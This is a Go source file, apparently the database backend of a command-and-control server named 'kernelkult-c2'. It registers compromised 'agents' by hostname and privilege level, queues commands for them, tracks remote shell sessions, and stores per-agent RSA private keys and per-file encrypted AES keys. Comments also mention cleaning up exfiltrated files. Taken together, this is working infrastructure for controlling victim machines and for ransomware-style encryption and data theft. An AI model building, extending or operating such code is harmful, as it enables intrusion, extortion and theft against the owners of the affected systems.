package agent

import (
	"database/sql"
	"encoding/base64"
	"time"

	kcrypto "github.com/ash7x/kernelkult-c2/internal/crypto"
	_ "github.com/mattn/go-sqlite3"
)

// Agent represents a registered agent record.
type Agent struct {
	ID        string    `json:"id"`
	OS        string    `json:"os"`
	Hostname  string    `json:"hostname"`
	Integrity string    `json:"integrity"`
	PublicKey string    `json:"public_key"`
	LastSeen  time.Time `json:"last_seen"`
	Status    string    `json:"status"`
}

// Command represents a queued command for an agent.
type Command struct {
	ID        int64     `json:"id"`
	AgentID   string    `json:"agent_id"`
	Type      string    `json:"type"`
	Args      string    `json:"args"`
	Status    string    `json:"status"`
	CreatedAt time.Time `json:"created_at"`
}

// DB wraps the SQLite connection and provides CRUD operations.
// Fix #3: masterKey is used to encrypt/decrypt RSA private keys at rest.
type DB struct {
	conn      *sql.DB
	masterKey []byte
}

// InitDB opens the SQLite file and creates tables if they do not exist.
func InitDB(path string, masterKey []byte) (*DB, error) {
	conn, err := sql.Open("sqlite3", path+"?_journal_mode=WAL&_parse_time=true&_busy_timeout=5000&_loc=UTC")
	if err != nil {
		return nil, err
	}

	schema := `
	CREATE TABLE IF NOT EXISTS agents (
		id TEXT PRIMARY KEY,
		os TEXT NOT NULL,
		hostname TEXT NOT NULL,
		public_key TEXT,
		private_key TEXT,
		last_seen DATETIME DEFAULT (strftime('%Y-%m-%d %H:%M:%S', 'now')),
		status TEXT DEFAULT 'active',
		integrity TEXT DEFAULT 'Medium'
	);
	CREATE TABLE IF NOT EXISTS commands (
		id INTEGER PRIMARY KEY AUTOINCREMENT,
		agent_id TEXT NOT NULL,
		type TEXT NOT NULL,
		args TEXT DEFAULT '',
		status TEXT DEFAULT 'pending',
		created_at DATETIME DEFAULT (strftime('%Y-%m-%d %H:%M:%S', 'now')),
		FOREIGN KEY(agent_id) REFERENCES agents(id)
	);
	CREATE TABLE IF NOT EXISTS sessions (
		agent_id TEXT PRIMARY KEY,
		active INTEGER DEFAULT 0,
		created_at DATETIME DEFAULT (strftime('%Y-%m-%d %H:%M:%S', 'now')),
		FOREIGN KEY(agent_id) REFERENCES agents(id)
	);
	CREATE TABLE IF NOT EXISTS encrypted_files (
		id INTEGER PRIMARY KEY AUTOINCREMENT,
		agent_id TEXT NOT NULL,
		file_path TEXT NOT NULL,
		encrypted_key TEXT NOT NULL,
		created_at DATETIME DEFAULT (strftime('%Y-%m-%d %H:%M:%S', 'now')),
		FOREIGN KEY(agent_id) REFERENCES agents(id)
	);
	`
	if _, err := conn.Exec(schema); err != nil {
		return nil, err
	}

	// Migration: Add integrity column if it doesn't exist (for existing DBs)
	conn.Exec("ALTER TABLE agents ADD COLUMN integrity TEXT DEFAULT 'Medium'")

	return &DB{conn: conn, masterKey: masterKey}, nil
}

// Close closes the database connection.
func (db *DB) Close() error {
	return db.conn.Close()
}

// RegisterAgent inserts or updates an agent record.
// Fix #3: privKey is AES-GCM encrypted before storage using the master key.
func (db *DB) RegisterAgent(id, osName, hostname, integrity, pubKey, privKey string) error {
	// Encrypt the private key before storing
	encPrivKey := privKey // fallback to plaintext if master key not set (e.g. tests)
	if len(db.masterKey) == 32 {
		encrypted, err := kcrypto.EncryptPrivKey(db.masterKey, []byte(privKey))
		if err == nil {
			encPrivKey = base64.StdEncoding.EncodeToString(encrypted)
		}
	}

	_, err := db.conn.Exec(`
		INSERT INTO agents (id, os, hostname, integrity, public_key, private_key, last_seen, status)
		VALUES (?, ?, ?, ?, ?, ?, strftime('%Y-%m-%d %H:%M:%S', 'now'), 'active')
		ON CONFLICT(id) DO UPDATE SET
			os = excluded.os,
			hostname = excluded.hostname,
			integrity = excluded.integrity,
			last_seen = strftime('%Y-%m-%d %H:%M:%S', 'now'),
			status = 'active'
	`, id, osName, hostname, integrity, pubKey, encPrivKey)
	return err
}

// GetPrivKey retrieves and decrypts the private key for a given agent.
func (db *DB) GetPrivKey(agentID string) (string, error) {
	var encPrivKey string
	err := db.conn.QueryRow(`SELECT COALESCE(private_key,'') FROM agents WHERE id = ?`, agentID).Scan(&encPrivKey)
	if err != nil {
		return "", err
	}

	// Try to decrypt (if master key is set and value looks like base64 ciphertext)
	if len(db.masterKey) == 32 && encPrivKey != "" && encPrivKey[0] != '-' {
		decoded, err := base64.StdEncoding.DecodeString(encPrivKey)
		if err == nil {
			plaintext, err := kcrypto.DecryptPrivKey(db.masterKey, decoded)
			if err == nil {
				return string(plaintext), nil
			}
		}
	}
	return encPrivKey, nil
}

// UpdateLastSeen refreshes the agent heartbeat timestamp.
func (db *DB) UpdateLastSeen(id string) error {
	_, err := db.conn.Exec(`UPDATE agents SET last_seen = strftime('%Y-%m-%d %H:%M:%S', 'now'), status = 'active' WHERE id = ?`, id)
	return err
}

// ListAgents returns all agents.
func (db *DB) ListAgents() ([]Agent, error) {
	rows, err := db.conn.Query(`SELECT id, os, hostname, COALESCE(public_key,''), last_seen, status, COALESCE(integrity,'Medium') FROM agents ORDER BY last_seen DESC`)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	var agents []Agent
	for rows.Next() {
		var a Agent
		if err := rows.Scan(&a.ID, &a.OS, &a.Hostname, &a.PublicKey, &a.LastSeen, &a.Status, &a.Integrity); err != nil {
			return nil, err
		}
		agents = append(agents, a)
	}
	return agents, nil
}

// GetAgent returns a specific agent by ID.
func (db *DB) GetAgent(id string) (*Agent, error) {
	var a Agent
	err := db.conn.QueryRow(`SELECT id, os, hostname, COALESCE(public_key,''), last_seen, status FROM agents WHERE id = ?`, id).
		Scan(&a.ID, &a.OS, &a.Hostname, &a.PublicKey, &a.LastSeen, &a.Status)
	if err != nil {
		return nil, err
	}
	return &a, nil
}

// QueueCommand inserts a pending command for an agent.
func (db *DB) QueueCommand(agentID, cmdType, args string) (int64, error) {
	res, err := db.conn.Exec(`INSERT INTO commands (agent_id, type, args, created_at) VALUES (?, ?, ?, strftime('%Y-%m-%d %H:%M:%S', 'now'))`, agentID, cmdType, args)
	if err != nil {
		return 0, err
	}
	return res.LastInsertId()
}

// ClearPendingCommandsOfType marks all pending commands of a specific type as 'sent' (effectively canceling them).
func (db *DB) ClearPendingCommandsOfType(agentID, cmdType string) error {
	_, err := db.conn.Exec(`UPDATE commands SET status = 'sent' WHERE agent_id = ? AND type = ? AND status = 'pending'`, agentID, cmdType)
	return err
}

// FetchPendingCommands retrieves and atomically marks as 'sent' all pending commands for an agent.
// Fix #7: Uses a single transaction to eliminate the SELECT/UPDATE race condition.
func (db *DB) FetchPendingCommands(agentID string) ([]Command, error) {
	tx, err := db.conn.Begin()
	if err != nil {
		return nil, err
	}
	defer tx.Rollback()

	rows, err := tx.Query(
		`SELECT id, agent_id, type, args, status, created_at FROM commands WHERE agent_id = ? AND status = 'pending' ORDER BY id ASC`,
		agentID,
	)
	if err != nil {
		return nil, err
	}

	var cmds []Command
	for rows.Next() {
		var c Command
		var ca string
		if err := rows.Scan(&c.ID, &c.AgentID, &c.Type, &c.Args, &c.Status, &ca); err != nil {
			rows.Close()
			return nil, err
		}
		c.CreatedAt, _ = time.Parse("2006-01-02 15:04:05", ca)
		cmds = append(cmds, c)
	}
	rows.Close()

	// Atomically mark all fetched commands as 'sent' within the same transaction
	for _, c := range cmds {
		tx.Exec(`UPDATE commands SET status = 'sent' WHERE id = ?`, c.ID)
	}

	return cmds, tx.Commit()
}

// PruneStaleAgents marks agents that haven't checked in within the given duration as 'dead'.
func (db *DB) PruneStaleAgents(timeout time.Duration) (int64, error) {
	cutoff := time.Now().UTC().Add(-timeout).Format("2006-01-02 15:04:05")
	res, err := db.conn.Exec(`UPDATE agents SET status = 'dead' WHERE last_seen < ? AND status = 'active'`, cutoff)
	if err != nil {
		return 0, err
	}
	return res.RowsAffected()
}

// SetSession sets the shell session state for an agent.
func (db *DB) SetSession(agentID string, active bool) error {
	activeInt := 0
	if active {
		activeInt = 1
	}
	_, err := db.conn.Exec(`
		INSERT INTO sessions (agent_id, active, created_at)
		VALUES (?, ?, strftime('%Y-%m-%d %H:%M:%S', 'now'))
		ON CONFLICT(agent_id) DO UPDATE SET active = excluded.active, created_at = strftime('%Y-%m-%d %H:%M:%S', 'now')
	`, agentID, activeInt)
	return err
}

// SaveEncryptedKey stores an encrypted AES key for a specific file on an agent.
func (db *DB) SaveEncryptedKey(agentID, filePath, encryptedKey string) error {
	_, err := db.conn.Exec(`INSERT INTO encrypted_files (agent_id, file_path, encrypted_key, created_at) VALUES (?, ?, ?, strftime('%Y-%m-%d %H:%M:%S', 'now'))`, agentID, filePath, encryptedKey)
	return err
}

// DeleteAgent removes an agent and all associated records from the database.
// Fix #12: Returns the list of exfil filenames owned by the agent for disk cleanup.
func (db *DB) DeleteAgent(id string) ([]string, error) {
	// Collect exfil filenames before deleting
	var exfilFiles []string
	rows, err := db.conn.Query(`SELECT file_path FROM encrypted_files WHERE agent_id = ?`, id)
	if err == nil {
		defer rows.Close()
		for rows.Next() {
			var fp string
			if rows.Scan(&fp) == nil {
				exfilFiles = append(exfilFiles, fp)
			}
		}
	}

	tx, err := db.conn.Begin()
	if err != nil {
		return nil, err
	}

	// Delete from all tables that reference agent_id
	tables := []string{"commands", "sessions", "encrypted_files"}
	for _, table := range tables {
		if _, err := tx.Exec("DELETE FROM "+table+" WHERE agent_id = ?", id); err != nil {
			tx.Rollback()
			return nil, err
		}
	}

	// Finally delete the agent itself
	if _, err := tx.Exec("DELETE FROM agents WHERE id = ?", id); err != nil {
		tx.Rollback()
		return nil, err
	}

	return exfilFiles, tx.Commit()
}

// DeleteAllAgents removes all agents and all associated records from the database.
func (db *DB) DeleteAllAgents() error {
	tx, err := db.conn.Begin()
	if err != nil {
		return err
	}

	tables := []string{"commands", "sessions", "encrypted_files", "agents"}
	for _, table := range tables {
		if _, err := tx.Exec("DELETE FROM " + table); err != nil {
			tx.Rollback()
			return err
		}
	}

	return tx.Commit()
}
